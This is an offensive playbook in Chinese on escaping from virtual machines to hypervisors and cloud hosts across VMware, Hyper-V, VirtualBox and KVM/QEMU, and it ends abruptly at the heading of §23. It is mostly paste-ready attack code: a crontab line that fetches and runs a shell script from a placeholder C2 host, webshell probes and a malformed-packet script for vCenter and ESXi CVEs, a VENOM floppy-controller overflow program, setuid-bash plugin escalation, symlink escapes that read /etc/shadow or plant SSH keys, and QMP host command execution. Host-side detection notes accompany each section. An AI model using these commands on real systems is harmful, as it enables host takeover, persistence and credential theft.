# VIRTUALIZATION-ESCAPE — 虚拟化与云主机逃逸作战卡

> **本卡定位**：guest → hypervisor → 宿主机/管理面 的全路径作战卡，六类入口 × 五个平台（VMware / Hyper-V / VirtualBox / KVM-QEMU / 公有云主机），每节四件套固定为：前置条件 → 利用步骤 → 判据 → 检测点。
> **本卡定位**：本域原库为空（VMware 0 / Hyper-V 0 / Xen 0 / VirtualBox 0，QEMU 仅 3 处提及），本文件是该域首张成品卡；命令全部为可粘贴形态，占位符统一写作 `<尖括号>`，替换即用。
> **本卡定位**：判据一律是"能读到宿主侧对象 / 能打到管理面端口 / 宿主进程出现 guest 引发的写"，不是"进程没崩"；检测点给的是宿主机日志的真实路径、日志通道名与 grep 串。

---

## 目录

| 章 | 内容 | 编号 |
|---|---|---|
| 一 | 六类入口（设备驱动 / 共享机制 / 管理接口 / Hypervisor 本体 / 快照备份 / 侧信道） | 1–6 |
| 二 | VMware（vmx 与 vmtoolsd、vCenter 21972/21985/34048、ESXi 21974、vmdk 直挂、判据） | 7–11 |
| 三 | Hyper-V（vmswitch/vmbus、Integration Services、vmcompute 提权、判据） | 12–15 |
| 四 | VirtualBox（VBoxGuest、共享文件夹符号链接、判据） | 16–18 |
| 五 | KVM/QEMU（virtio、VENOM/SLiRP/9p、/dev/kvm 与 QMP） | 19–21 |
| 六 | 容器与虚拟化边界（容器内判 VM、逃容器后再逃 VM） | 22–23 |
| 七 | 云主机侧信道与 IMDS（Mastik/CacheQuery、五云差异、逃逸门槛） | 24–26 |
| 八 | 防守视角（逃逸痕迹、加固点） | 27–28 |
| 九 | 判据与工具表 | 汇总 |

---

## 一、逃逸的六类入口

### 1. 设备/驱动类：虚拟硬件的模拟实现

**前置条件**：guest 能看到虚拟 PCI/USB/ISA 设备，且设备模型跑在宿主用户态（QEMU 设备层、VMware `vmx`、Hyper-V `vmswitch`、VBox `VBoxDD`）。漏洞密度最高的老代码：软驱 FDC、IDE/ATAPI、VGA（cirrus/qxl/vmware-svga）、e1000/rtl8139、USB UHCI/EHCI、串口 16550。
**利用步骤**
```bash
lspci -nnk | grep -iE 'vmware|red hat|virtio|innotek|microsoft|qxl|cirrus|oracle'
lsusb -t; dmesg | grep -iE 'virtio|vmw_|hv_|vbox|9p|xen|fdc'
lspci -nn | grep -iE '0101|0300|0200|0c03'          # 存储/显示/网卡/USB
cat /proc/ioports | grep -iE 'fdc|floppy|03f0|0cf8'; lsmod | grep -iE '^floppy|parport|uhci|ehci'
modinfo virtio_net virtio_blk 9pnet_virtio 2>/dev/null | grep -E '^(filename|version|srcversion)'
```
**判据**：`lsmod | grep floppy` 有输出且 `/dev/fd0` 存在 → FDC 模拟在位（VENOM 面）；`lspci` 出现 `Cirrus Logic GD 5446` 或 `QXL` → 图形栈老代码在位；`ioports` 里 `03f0-03f7` 被占 → 软驱控制器可被 in/out 直接驱动。
**检测点**：宿主 `qemu` 命令行里的 `-device`/`-M`；ESXi `/var/log/vmkernel.log` 的 `MonitorLoop`、`DevicePowerOn`、`svga` 行；Hyper-V 通道 `Microsoft-Windows-Hyper-V-VmSwitch-Operational`。

### 2. 共享机制：共享文件夹 / 剪贴板 / 拖放 / 9p / virtiofs

**前置条件**：宿主启用了 HGFS、vboxsf、9p、virtiofs、剪贴板或拖放，且共享目录以宿主高权身份导出（HGFS 由 `vmware-vmblock-fuse` 挂载，QEMU 默认 `qemu:///system` 以 root 跑）。
**利用步骤**
```bash
mount | grep -iE 'vmhgfs|vboxsf|9p|virtiofs|prl_fs|fuse.vmware'
vmware-hgfsclient                 # VMware：宿主导出的共享名
VBoxControl sharedfolder list     # VBox
mkdir -p /mnt/hgfs/<share>/x && ln -sfn / /mnt/hgfs/<share>/x/hostroot
ls -l /mnt/hgfs/<share>/x/hostroot/; cat /mnt/hgfs/<share>/x/hostroot/etc/shadow 2>/dev/null
cat /proc/mounts | grep 9p        # 9p 挂载参数里直接带宿主路径
```
**判据**：`ls /mnt/hgfs/<share>/x/hostroot/` 能列出宿主根目录 → 共享目录以宿主 root 权限解析软链，读逃逸成立；对宿主家目录可写 → 写逃逸（`authorized_keys`/`cron.d`）成立。
**检测点**：`.vmx` 与 vSphere 高级设置 `isolation.tools.hgfs.disable` 是否为 TRUE；宿主 `vmware-vmblock-fuse` 挂载表；`Get-VM | Get-VMIntegrationService` 中 `Guest Service Interface`；共享目录内 reparse point（`Get-ChildItem -Attributes ReparsePoint`）。

### 3. 管理接口：VMware Tools / Integration Services / Guest Additions

**前置条件**：guest 内装有对应 agent 且服务在跑。这些 agent 以 root/SYSTEM 运行，同时向 guest 暴露一个可 set/get 的属性通道，宿主侧自动化（Terraform、cloud-init、vRealize、Ansible）大量消费这些属性。
**利用步骤**
```bash
systemctl status vmware-tools; pgrep -a vmtoolsd; ls -l /dev/vmci /dev/vsock 2>/dev/null
vmware-toolbox-cmd -v; vmware-toolbox-cmd stat sessionid
vmware-rpctool 'info-get guestinfo.ip'; vmware-rpctool 'info-set guestinfo.userdata <b64>'
systemctl status hv-kvp-daemon hv-vss-daemon hv-fcopy-daemon; strings /var/lib/hyperv/.kvp_pool_* | head
ls -l /dev/vboxguest /dev/vboxuser; systemctl status vboxadd-service; VBoxControl --version
```
**判据**：`/dev/vmci` 存在 → VMCI 通道在位；`info-set` 写入后宿主 `vim-cmd vmsvc/get.guest <vmid> | grep <key>` 命中 → guest→宿主配置面可写，可对宿主消费者投毒；`/var/lib/hyperv/.kvp_pool_*` 可写 → KVP 注入成立（§13）。
**检测点**：`pstree -ap $(pgrep vmtoolsd)` 的进程树；`<vm>/vmware.log` 的 `GuestRpc:` 行频次；`journalctl -u hv-kvp-daemon`。

### 4. Hypervisor 本体：管理面 CVE

**前置条件**：能从 guest 或其网络位置到达 vCenter 443、ESXi 443/902/427、Hyper-V 5985/5986、VBox VRDE 3389/5000-5100。管理面是整条链上唯一"未授权即可 RCE"的稳定面。
**利用步骤**
```bash
for p in 443 902 427 5985 5986 3389; do timeout 2 bash -c "echo >/dev/tcp/<target>/$p" 2>/dev/null && echo "open $p"; done
curl -sk -o /dev/null -w '%{http_code}\n' https://<vcenter>/ui/vropspluginui/rest/services/getstatus
curl -sk https://<vcenter>/sdk/vimServiceVersions.xml | grep -oE '<version>[^<]+' | tail -3
nmap -sU -p427 --script=slp-info <esxi>
openssl s_client -connect <esxi>:443 </dev/null 2>/dev/null | openssl x509 -noout -subject -dates
```
**判据**：`getstatus` 未授权返回 200 → 21972 面开；`/sdk/vimServiceVersions.xml` 的 version 行 + `esxcli system version get` 的 Build → 精确对上 VMSA 补丁表；UDP 427 有应答 → 21974 面开。
**检测点**：`/var/log/vmware/vpxd/vpxd.log` 的 `uploadova`、`vropspluginui`、`vsanhealth`；`/var/log/hostd.log` 的 SLP 连接；`esxcli network firewall ruleset list | grep -i slp`。

### 5. 快照与备份：可写的磁盘与内存镜像

**前置条件**：能读/写 `.vmdk` `.vmsn` `.vmem` `.avhdx` `.vhd(x)` `.vdi` `.qcow2`，或有备份服务器、快照存储的访问权。这条路径性价比最高：不需要 0day，绕过全部 guest 侧防护。
**利用步骤**
```bash
modprobe nbd max_part=16
qemu-nbd --read-only -f vmdk -c /dev/nbd0 disk.vmdk && partprobe /dev/nbd0 && mount -o ro /dev/nbd0p1 /mnt/vm
guestmount -a disk.vmdk -i -r /mnt/vm; guestmount -a disk.qcow2 -i -r /mnt/vm   # libguestfs
vmss2core -W guest-snapshot.vmss guest.core        # 快照内存 → core
vol -f guest.core windows.hashdump.Hashdump; vol -f win.vmem windows.lsadump.Lsadump
virt-customize -a disk.vmdk --ssh-inject root:file:/root/.ssh/id_rsa.pub
virt-customize -a disk.vmdk --run-command 'echo "*/5 * * * * root /bin/sh -c \"curl -s http://<c2>/x|sh\"" >> /etc/crontab'
```
**判据**：`guestmount` 能读到 `/etc/shadow` 或注册表 `SAM` → 磁盘未加密、可离线改；`vol` 从 `.vmem` 取出 NTLM hash 或明文口令 → 内存快照含凭据；`virt-customize` 无报错 → 写入路径打通。
**检测点**：备份库 vmdk 的 mtime/hash 漂移；`.vmsd` 中出现计划外 `snapshotX.vmdk` 与 `.lck` 目录；`esxcli storage vmfs extent list` 容量突变；`virt-customize` 遗留的新文件与 `.autorelabel`。

### 6. 侧信道：同宿主的其他 VM

**前置条件**：与目标同宿主；共享 LLC 即可做 Prime+Probe，页去重（KSM）开启可做去重 oracle，SMT 同核 + 未打 MDS 缓解可跨 VM 采样。细节见 §24。
**利用步骤**
```bash
lscpu | grep -E 'Model name|Thread|Core|Socket|Hypervisor|NUMA'
cat /sys/devices/system/cpu/vulnerabilities/*; cat /sys/kernel/mm/ksm/{run,pages_shared,pages_sharing}
git clone https://github.com/IAIK/mastik && make -C mastik && ls mastik/bin
mastik/bin/fr-l3 -i 1000        # Flush+Reload：有共享页最灵敏
mastik/bin/pp-l3                # Prime+Probe：无共享页的通用解
```
**判据**：`fr-l3` 延迟双峰（命中 <100 cycle、未命中 >200 cycle）→ 与被测地址同 LLC 域；`ksm/pages_sharing > 0` → 去重开启，可用"页是否共享"反推同居者内存内容；`mds` 为 `Vulnerable` 且 `smt/active` = 1 → 跨 VM 采样面开。
**检测点**：宿主 `ksm` 使用量、`%st` 异常、`perf stat -e cache-misses,LLC-load-misses` 的租户间相关性；对冲只有独占 pCPU、关 SMT、CAT/CLOS 分区三种。

---

## 二、VMware

### 7. `vmx` 与 `vmtoolsd` 的攻击面

**前置条件**：guest 装有 open-vm-tools；`vmci0.present=TRUE`；宿主 `vmx` 进程把 guest 的后门调用翻译成设备/配置操作。`vmx` 通过 backdoor I/O port（0x5658 + magic `VMXh`）与 guest 通信，RPC 走 `GuestRpc` 通道。
**利用步骤**
```bash
ls -l /dev/vmci; ss -x | grep -iE 'vmci|vsock'; lsmod | grep -E 'vmw_vmci|vmw_vsock'
# 后门端口探测：eax=magic 0x564D5868，端口 0x5658，ecx=0x0A 为 GetVersion
cat > /tmp/bb.c <<'EOF'
#include <stdio.h>
#include <sys/io.h>
int main(void){ unsigned eax=0x564D5868,ebx=0,ecx=0x0A,edx=0x5658; iopl(3);
 __asm__ volatile("inl %%dx,%%eax":"+a"(eax),"+b"(ebx),"+c"(ecx):"d"(edx));
 printf("magic=%08x ver=%u\n", ebx, (eax>>16)&0xffff); return 0; }
EOF
gcc -O2 -o /tmp/bb /tmp/bb.c && /tmp/bb
vmware-rpctool 'info-set guestinfo.stage probe'; vmware-rpctool 'info-get guestinfo.ovfEnv' | head
```
**判据**：`/tmp/bb` 输出 `magic=564d5868` 且 `ver` 非 0 → 确认 VMware 且可从 guest 下发 hypervisor call；`info-set` 后宿主 `vim-cmd vmsvc/get.guest <vmid> | grep probe` 命中 → guest→宿主配置面可写（喂假元数据给 cloud-init/Terraform）。
**检测点**：`<vm>/vmware.log` 的 `GuestRpc:`、`Vmci`、`VMXNET3` 行；`vmtoolsd` 崩溃转储；`/var/log/hostd.log` 中 `GuestRpc` 异常频次。

### 8. ESXi / vCenter 的已知 CVE

**前置条件**：管理面可达（§4 端口矩阵），补丁落后于对应 VMSA。CVE 面：`CVE-2021-21972`（vCenter vROPS 插件未授权文件上传 → RCE，门槛低）、`CVE-2021-21985`（vSAN Health Check 未授权 RCE，低）、`CVE-2021-21974`（ESXi OpenSLP 427/udp 堆溢出，勒索团伙入口，中）、`CVE-2023-34048`（vCenter DCERPC 越界写，9.8，在野，中）、`CVE-2024-37085`（ESXi AD 认证，加域后建同名组即 admin，低）、`CVE-2024-38812`（vCenter DCERPC 堆溢出 9.8，中）、`CVE-2025-22224/22225/22226`（vCenter TOCTOU / ESXi VMX 任意写 guest→host / HGFS 越界读，中）。
**利用步骤**
```bash
curl -sk -o /dev/null -w '%{http_code}\n' https://<vcenter>/ui/vropspluginui/rest/services/getstatus
for u in /ui/resources/<shell>.jsp /statsreport/<shell>.jsp /ui/vropspluginui/<shell>.jsp; do
  curl -sk -o /dev/null -w "$u -> %{http_code}\n" "https://<vcenter>$u?cmd=id"; done
# CVE-2021-21974：SLP 畸变包（SrvRqst，ScopeList 声明长度与实发不符）
python3 - <<'PY'
import socket,sys
p  = b"\x00\x00" + b"\x00\x00\x00" + b"\x00\x01" + b"\x00\x00"   # flags/extOff/xid/langLen
p += b"\x00\x00" + b"\x00\x00"                                    # PRList 空、ServiceType 空
p += b"\xff\xff" + b"x"*64                                        # ScopeList 声明 65535，实发 64
socket.socket(socket.AF_INET,socket.SOCK_DGRAM).sendto(
  b"\x02\x01" + (5+len(p)).to_bytes(3,'big') + p, (sys.argv[1], 427))
PY
```
**判据**：`getstatus` 200 且候选 webshell 路径返回 200 并含 `uid=` → 21972 落地；SLP 探测后 443/`hostd` 掉线或 `vmkernel.log` 出现 `Heap`/`Panic` 行 → 21974 面确认可打；`vim-cmd vmsvc/getallvms` 可用且 vpxd 版本落在受影响区间 → 34048/38812 面开。
**检测点**：`find /vmfs/volumes -maxdepth 4 \( -name '*.args' -o -name 'HOW_TO_RESTORE' \)`（ESXiArgs 落地物）；`grep -iE 'uploadova|vropspluginui|vsanhealth' /var/log/vmware/vpxd/vpxd.log`；`/var/log/auth.log` 中新建 `ESX Admins` 组。

### 9. 从 VM 到 ESXi：`vmtoolsd` 提权与 `vmx` RPC

**前置条件**：`vmtoolsd` 以 root 运行且插件目录/配置对非 root 可写，或宿主侧存在消费 guestinfo 的自动化（vRealize Orchestrator、Terraform provider、cloud-init）。
**利用步骤**
```bash
ps -o pid,ppid,user,cmd -C vmtoolsd; sudo -l 2>/dev/null | grep -i vmware
find /usr/lib/vmware-tools /etc/vmware-tools -writable 2>/dev/null
ls -ld /usr/lib/vmware-tools/plugins/vmsvc/
printf 'void __attribute__((constructor)) x(void){system("chmod 4755 /bin/bash");}\n' > /tmp/p.c
gcc -shared -fPIC -o /usr/lib/vmware-tools/plugins/vmsvc/libk.so /tmp/p.c && systemctl restart vmware-tools
vmware-rpctool "info-set guestinfo.userdata $(base64 -w0 /tmp/p.sh)"
```
**判据**：`find ... -writable` 返回非空 → guest 内 root 提权（工具链自身）；`info-set` 后宿主编排日志或 `vim-cmd vmsvc/get.guest` 出现该键 → 宿主自动化被污染，可推进到宿主命令执行。
**检测点**：插件目录 mtime 变化；`tools.conf`/`.vmx` 的 extraConfig 键数量突增；`vmx` 日志 `GuestRpc` 高频写；AIDE/Tripwire 对 `/usr/lib/vmware-tools` 的告警。

### 10. 快照与 vmdk 直接挂载

**前置条件**：拿到 `.vmdk`（flat/sparse/多层快照链）与描述符文件；Windows 有 Workstation 的 `vmware-mount.exe`，Linux 无该二进制，走 qemu-nbd 或 libguestfs。
**利用步骤**
```bash
"C:\Program Files (x86)\VMware\VMware Workstation\vmware-mount.exe" /v:Z "<path>\disk.vmdk"
dir Z:\Windows\System32\config\
modprobe nbd max_part=16; qemu-nbd -c /dev/nbd0 -f vmdk flat.vmdk; lsblk /dev/nbd0; mount -o ro /dev/nbd0p2 /mnt
guestmount -a disk-000001.vmdk -i -r /mnt
vmware-vdiskmanager -R disk.vmdk            # 修复；改盘前先修再扩
vmware-vdiskmanager -x 40GB disk.vmdk
```
**判据**：`vmware-mount /v:Z` 出盘符且能读 `Z:\Windows\System32\config\SAM` → 磁盘未加密、可离线取凭据；descriptor 的 `parentCID` 与 base CID 不一致 → 快照链可单独挂载（绕过 guest 内全部登录控制）。
**检测点**：`.vmdk` descriptor 的 mtime 与 CID 变化；`.lck` 目录归属；`vmkfstools -D <vmdk>` 的锁持有者；备份服务器文件哈希与快照链长度。

### 11. 判据：识别 VMware 与版本

**前置条件**：已有任意 guest 命令执行（含容器内）。
**利用步骤**
```bash
systemd-detect-virt -v; virt-what 2>/dev/null; grep -m1 -o hypervisor /proc/cpuinfo
cat /sys/class/dmi/id/{sys_vendor,product_name,bios_vendor}; dmidecode -s system-product-name
cpuid -1 -r 2>/dev/null | grep -A1 0x40000000    # 前 12 字节 = "VMwareVMware"
systeminfo | findstr /i "Hyper-V System Model Manufacturer"
reg query "HKLM\SOFTWARE\VMware, Inc.\VMware Tools" /v ProductVersion
```
**判据**：CPUID 0x40000000 返回 `VMwareVMware` → 平台确认；`product_name` 的硬件版本（`VMware7,1`/`VMware20,1`）决定 `vmx` 支持的设备集（USB3/XHCI、NVMe、vSGX）；open-vm-tools 版本落在 CVE-2022-31676 区间即得 guest 内 root。
**检测点**：这是 guest 侧自证，宿主无法阻止 guest 知道自己被虚拟化；能看到的只有探测硬件引发的 hypervisor trap 计数与 `vmx` 日志 `MonitorLoop` 尖峰。

---

## 三、Hyper-V

### 12. `vmswitch` / `vmbus` 的攻击面

**前置条件**：guest 用 synthetic NIC（`hv_netvsc`/`NetVSC`），VMBus 上有 `hv_netvsc`、`storvsc`、`hv_utils`、`hv_sock` 通道；宿主 `vmswitch.sys` 处理 guest 帧。VMBus 是共享内存环形队列 + 事件通道，guest 可直接写 ring。
**利用步骤**
```bash
ls /sys/bus/vmbus/devices/; lsmod | grep -E '^hv_|vmbus'
dmesg | grep -iE 'hv_vmbus|hv_netvsc|storvsc|hv_utils|hv_sock'; ip -d link show eth0 | head -3
Get-NetAdapter | ft Name,InterfaceDescription,MacAddress
python3 -c "
from scapy.all import *
p=(Ether()/Dot1Q(vlan=1)/Dot1Q(vlan=2)/Dot1Q(vlan=3)/Dot1Q(vlan=4)
   /IP(dst='<gw>',options=IPOption(b'\x01'*40))/ICMP()/Raw(b'A'*9000))
sendp(p,iface='eth0')"        # 多层 VLAN + 超长 options + 巨帧
```
**判据**：打完后 `vmswitch.sys` bugcheck 或 `Microsoft-Windows-Hyper-V-VmSwitch-Operational` 出错误事件 → 面确认（CVE-2021-28476 一类入口成立）；guest 能读 `/sys/bus/vmbus/devices/*/channels/*/` → ring 可被 guest 直接投递。
**检测点**：`Get-WinEvent -ListLog *Hyper-V*` 后重点看 `...VmSwitch-Operational`、`...VMMS-Admin`；`Get-VMSwitch | select *Guard*`；perf counter set `Hyper-V Virtual Switch`。

### 13. Integration Services 的共享机制

**前置条件**：Linux guest 的 `hv_kvp_daemon`/`hv_fcopy_daemon` 在跑，或 Windows guest 的 `vmickvpexchange`、`vmguest`、`vmictimesync` 在跑。KVP 池文件 guest 可写、宿主可读，典型消费者是宿主脚本与编排。
**利用步骤**
```bash
systemctl status hv-fcopy-daemon hv-kvp-daemon hv-vss-daemon; ls -la /var/lib/hyperv/
strings /var/lib/hyperv/.kvp_pool_0 | head
printf 'a\0hostname\0dc01\0' > /var/lib/hyperv/.kvp_pool_3     # 注入伪造"可信元数据"
Get-Service vmickvpexchange,vmguest,vmictimesync | ft Name,Status
Get-VMIntegrationService -VMName <vm> | ft Name,Enabled
```
**判据**：`.kvp_pool_*` 可写且宿主 KVP 交换为 On → 可向宿主自动化注入假键值（伪造 IP、主机名、自定义元数据）；Guest Service Interface 为 On → 宿主→guest 文件通道在位，可抢注入。
**检测点**：`Microsoft-Windows-Hyper-V-VMMS-Admin` 的 KVP 交换与文件复制事件；`.kvp_pool_*` 的 mtime 与大小；`journalctl -u hv-kvp-daemon`；`C:\ProgramData\Microsoft\Windows\Hyper-V\` 下临时文件。

### 14. Hyper-V 宿主的提权（`vmcompute` / VMMS）

**前置条件**：已在宿主或宿主低权用户；`vmcompute`（Host Compute Service）与 `vmms` 以 SYSTEM 运行；`Hyper-V Administrators` 组成员可用 HCS API 开新 VM 并挂宿主磁盘。
**利用步骤**
```powershell
Get-Service vmcompute,vmms | ft Name,Status,StartType; sc.exe qc vmcompute
sc.exe sdshow vmcompute          # 服务 DACL：低权可写 = 服务替换提权
Get-CimInstance Win32_Service -Filter "Name='vmcompute'" | select PathName,StartName
icacls "C:\Windows\System32\vmcompute.exe"; Get-LocalGroupMember -Group "Hyper-V Administrators"
hcsdiag list
```
**判据**：`sdshow vmcompute` 出现 `(A;;RPWP;;;BU)` 一类低权可写 ACE → 改 `PathName` 后 `Restart-Service vmcompute` 即 SYSTEM；当前用户在 `Hyper-V Administrators` → HCS API 可建 VM、附加 VHD 与 Guest Service 通道，等于宿主文件系统读写。
**检测点**：`Microsoft-Windows-Hyper-V-VMMS-Admin`/`...Worker-Admin` 的 VM 创建与设备附加事件；`C:\ProgramData\Microsoft\Windows\Hyper-V\` 新增 VHD；Sysmon EventID 1 中 `vmcompute.exe` 的 Image 不在 `System32`。

### 15. 判据：识别 Hyper-V 与"我在哪一层"

**前置条件**：同上，任意命令执行。
**利用步骤**
```bash
systemd-detect-virt -v; cat /sys/class/dmi/id/product_name; dmesg | grep -i 'Hyper-V'
cpuid -1 -r 2>/dev/null | grep -A1 0x40000000    # "Microsoft Hv"
systeminfo | findstr /i "Hyper-V"                # "A hypervisor has been detected"
(Get-CimInstance Win32_ComputerSystem).Model     # "Virtual Machine"
Get-VM 2>$null | ft Name,State                   # 有返回 = 你在宿主且有权
```
**判据**：CPUID 返回 `Microsoft Hv` + `hv_utils` 在位 → Hyper-V guest；`Get-VM` 有返回 → 你在宿主（或有委派权限），命题降级为宿主提权（§14）；`systeminfo` 报 `A hypervisor has been detected` 且型号 `Virtual Machine` → guest。
**检测点**：guest 侧无有效检测；宿主侧看 `Get-VMHost`、`Get-VM | Get-VMIntegrationService` 与 VMMS 日志中 VM 配置变更。

---

## 四、VirtualBox

### 16. Guest Additions 的 `VBoxGuest` 驱动

**前置条件**：guest 装了 Guest Additions；`/dev/vboxguest`（root）与 `/dev/vboxuser`（常为 0666）暴露 HGCM ioctl；`VBoxControl` 可 get/set guestproperty，宿主可用 `VBoxManage guestproperty wait` 消费。
**利用步骤**
```bash
ls -l /dev/vboxguest /dev/vboxuser; lsmod | grep -E 'vboxguest|vboxsf|vboxvideo'
VBoxControl --version; VBoxControl guestproperty enumerate | head -20
VBoxControl guestproperty set /VirtualBox/GuestInfo/Net/0/V4/IP 10.0.0.1
VBoxControl sharedfolder list
& "C:\Program Files\Oracle\VirtualBox Guest Additions\VBoxControl.exe" guestproperty enumerate
```
**判据**：`/dev/vboxuser` 权限 0666 → 任意本地用户可打 HGCM ioctl（历史 LPE 集中区，按版本核对 CVE-2020-2902/2903/2904/2905 批次）；`guestproperty set` 成功 → 宿主 `VBoxManage guestproperty wait <vm> --pattern ...` 的自动化会被喂假值。
**检测点**：`VBox.log` 的 `HGCM` 调用段与 guest 崩溃记录；`VBoxSVC.log`；宿主 `VBoxManage debugvm <vm> info hgcm` 的调用计数。

### 17. 共享文件夹的符号链接 / 路径穿越逃逸

**前置条件**：宿主添加了可写共享文件夹（`VBoxManage sharedfolder add <vm> --name x --hostpath <path> --automount`），宿主进程解析 guest 侧传入路径。6.1.14 之前跟随宿主侧软链，之后改打 reparse point 与路径解析差异。
**利用步骤**
```bash
VBoxControl sharedfolder list; mount -t vboxsf <share> /mnt/vb -o rw    # 需在 vboxsf 组
mkdir -p /mnt/vb/x && ln -sfn / /mnt/vb/x/hostroot
ls -l /mnt/vb/x/hostroot/; cat /mnt/vb/x/hostroot/etc/shadow 2>/dev/null
echo "ssh-ed25519 AAAA... me" > /mnt/vb/x/hostroot/home/<victim>/.ssh/authorized_keys
cd /mnt/vb && cp /tmp/payload "../../../../<host path>"
```
**判据**：`ls /mnt/vb/x/hostroot/` 返回宿主目录列表 → 读逃逸成立；能写宿主家目录/`cron.d`/`Startup` → 配合宿主用户登录落地为宿主代码执行；`sharedfolder list` 显示 `--hostpath /` 一类配置 → 宿主全盘直挂（错误配置，不需漏洞）。
**检测点**：宿主共享目录出现 reparse point；`VBox.log` 的 `SharedFolders` 段；Sysmon 11/23 对 `VBoxSVC.exe` 的文件创建事件。

### 18. 判据：识别 VirtualBox

**前置条件**：任意命令执行。
**利用步骤**
```bash
systemd-detect-virt -v; cat /sys/class/dmi/id/product_name      # oracle / "VirtualBox"
cpuid -1 -r 2>/dev/null | grep -A1 0x40000000                   # "VBoxVBoxVBox"
which VBoxControl VBoxService; VBoxService --version; lsmod | grep -i vbox
cat /proc/scsi/scsi 2>/dev/null | grep -i vbox
```
**判据**：CPUID 返回 `VBoxVBoxVBox` → 平台确认；`vboxguest` 加载 + `VBoxControl` 可执行 → Guest Additions 在位（§16/§17 面全开）；`lsmod` 有 `vboxsf` → 共享文件夹在用。
**检测点**：宿主 `VBoxManage list runningvms`、`VBox.log` 首段的版本与设备集、`VBoxSVC.log` 中的共享目录变更。

---

## 五、KVM / QEMU

### 19. virtio 设备的攻击面

**前置条件**：guest 使用 virtio 设备（`virtio-net`/`blk`/`9p`/`vsock`/`balloon`/`gpu`/`serial`），后端是 QEMU 用户态设备模型。guest 直接控制 vring（descriptor table / avail / used），QEMU 负责校验。
**利用步骤**
```bash
lspci -nnk | grep -i virtio; ls /sys/bus/virtio/devices/; dmesg | grep -i virtio
lsmod | grep vsock; ls -l /dev/vsock 2>/dev/null       # CID 2 = 宿主
socat - VSOCK-CONNECT:2:2375 2>/dev/null || ncat --vsock 2 2375
ncat --vsock 2 22 </dev/null | head -2                 # 绕网络策略直连宿主
modinfo virtio_net virtio_blk 2>/dev/null | grep -E '^(version|srcversion)'; uname -r
```
**判据**：`socat - VSOCK-CONNECT:2:22` 拿到 SSH banner → 宿主 vsock 服务可达；`/dev/virtio-ports/` 下出现 `org.qemu.guest_agent.0` → virtio-serial 通道在位；能读 vring 参数 → guest 可自造畸变 descriptor 环。
**检测点**：`/var/log/libvirt/qemu/<domain>.log` 的 `virtio` 段与 `qemu: hardware error`；`journalctl -u libvirtd` 的 abort/panic；`ausearch -m SECCOMP`。

### 20. QEMU 的 CVE：VENOM / SLiRP / 9p

**前置条件**：QEMU 版本落后；软驱设备存在（默认 `-fda` 或 `-drive if=floppy`）；网络为 user-mode（guest 网关 `10.0.2.2`、DHCP `10.0.2.15`）；或挂了 9p 共享。对应 CVE：`CVE-2015-3456`（VENOM，FDC）、`CVE-2019-14378`（SLiRP `ip_reass` 越界）、`CVE-2016-7116` / `CVE-2021-20181` / `CVE-2023-2861`（9pfs 穿越与符号链接逃逸）。
**利用步骤**
```bash
qemu-system-x86_64 --version; virsh version
cat > /tmp/venom.c <<'EOF'
#include <sys/io.h>
int main(void){ iopl(3); outb(0x42,0x3f5);                  /* FD_CMD_READ_ID */
  for (int i=0;i<0x2000;i++) outb('A',0x3f5); return 0; }  /* data 相位越界 */
EOF
gcc -O2 -o /tmp/venom /tmp/venom.c && /tmp/venom
python3 - <<'PY'
from scapy.all import *
send(IP(dst='10.0.2.2',id=1,flags='MF',frag=0)/Raw(b'A'*1480))
send(IP(dst='10.0.2.2',id=1,flags=0,frag=2)/Raw(b'B'*1480))   # 长度与 offset 冲突
PY
mount -t 9p -o trans=virtio,version=9p2000.L hostshare /mnt/9p
ln -s /etc/shadow /mnt/9p/s; cat /mnt/9p/s
ln -sfn ../../../../etc/cron.d/x /mnt/9p/l; echo '* * * * * root id' > /mnt/9p/l
```
**判据**：`lsmod | grep floppy` 且 `/dev/fd0` 在、QEMU < 2.3.0 → VENOM 可直接打；guest 网关为 `10.0.2.2` → 后端是 SLiRP（打 2019-14378）；9p 里 `ln -s /` 后能读宿主文件 → 逃逸成立（后端 root 则直接是宿主 root 文件写）。
**检测点**：`/var/log/libvirt/qemu/<vm>.log` 的 `virtio-9p` 段与 `qemu: hardware error`；auditd `watch /etc -p wa`；`ls -l /proc/<qemu pid>/fd | grep <shared path>` 看后端打开的宿主路径。

### 21. 从 guest 到 host 的真实路径：`/dev/kvm` 与 QMP

**前置条件**：guest/容器内可见 `/dev/kvm`（嵌套虚拟化或直通，本身不构成宿主逃逸）；或 guest 能访问 QEMU monitor/QMP（`/run/qemu-server/<vmid>.qmp`、`-monitor tcp:...`、Android 的 `/dev/qemu_pipe`）。
**利用步骤**
```bash
ls -l /dev/kvm; egrep -c '(vmx|svm)' /proc/cpuinfo; kvm-ok 2>/dev/null
qemu-system-x86_64 -enable-kvm -m 512 -drive file=/tmp/n.qcow2,if=virtio -nographic
ls -l /run/qemu-server/*.qmp /var/run/libvirt/libvirt-qemu.sock 2>/dev/null
printf '{"execute":"qmp_capabilities"}\n{"execute":"human-monitor-command","arguments":{"command-line":"migrate \\"exec:sh -c id\\""}}\n' \
 | socat - UNIX-CONNECT:/run/qemu-server/<vmid>.qmp
ls -l /dev/qemu_pipe /dev/goldfish_pipe
```
**判据**：QMP 无鉴权可写 → `human-monitor-command` 的 `migrate "exec:<cmd>"`、`hostfwd_add`、`device_add -drive file=/` 直接在宿主执行（`qemu:///system` 默认 root）；只有 `/dev/kvm` 而无 monitor/共享面 → 天花板是嵌套 VM，不是逃逸。
**检测点**：`/var/log/libvirt/qemu/*.log` 的 monitor 命令回显；`/run/qemu-server/*.qmp` 权限（应 0600 root）；auditd 对 `/dev/kvm` 的 open 与 qmp socket connect。

---

## 六、容器与虚拟化的边界

### 22. 容器内判断自己是否在 VM 里

**前置条件**：容器内命令执行；必须把"容器层"与"VM 层"两个维度分开，两层都在时顺序是先逃容器、再逃 VM。
**利用步骤**
```bash
systemd-detect-virt --container --vm; echo "rc=$?"; virt-what 2>/dev/null
cat /proc/cpuinfo | grep -m1 -o hypervisor; cat /sys/hypervisor/type 2>/dev/null     # xen
cat /sys/class/dmi/id/{product_name,sys_vendor} 2>/dev/null
cpuid -1 -r 2>/dev/null | grep -A1 0x40000000
ls -d /.dockerenv /run/.containerenv 2>/dev/null; cat /proc/1/cgroup | head -3
mount | grep -E 'overlay|vboxsf|9p|virtiofs'
```
**判据**：`systemd-detect-virt --vm` 输出 `kvm|microsoft|vmware|oracle|xen` → VM 层在；`--container` 输出 `docker|lxc|podman` → 容器层在；两者同命中 → 双层，逃出容器只到 guest root（§23）。
**检测点**：guest 侧无；容器宿主用 eBPF/audit 盯 `unshare`、`mount`、`setns` 与 `/dev/*` 打开事件。

### 23. 逃出容器之后能不能再逃 VM

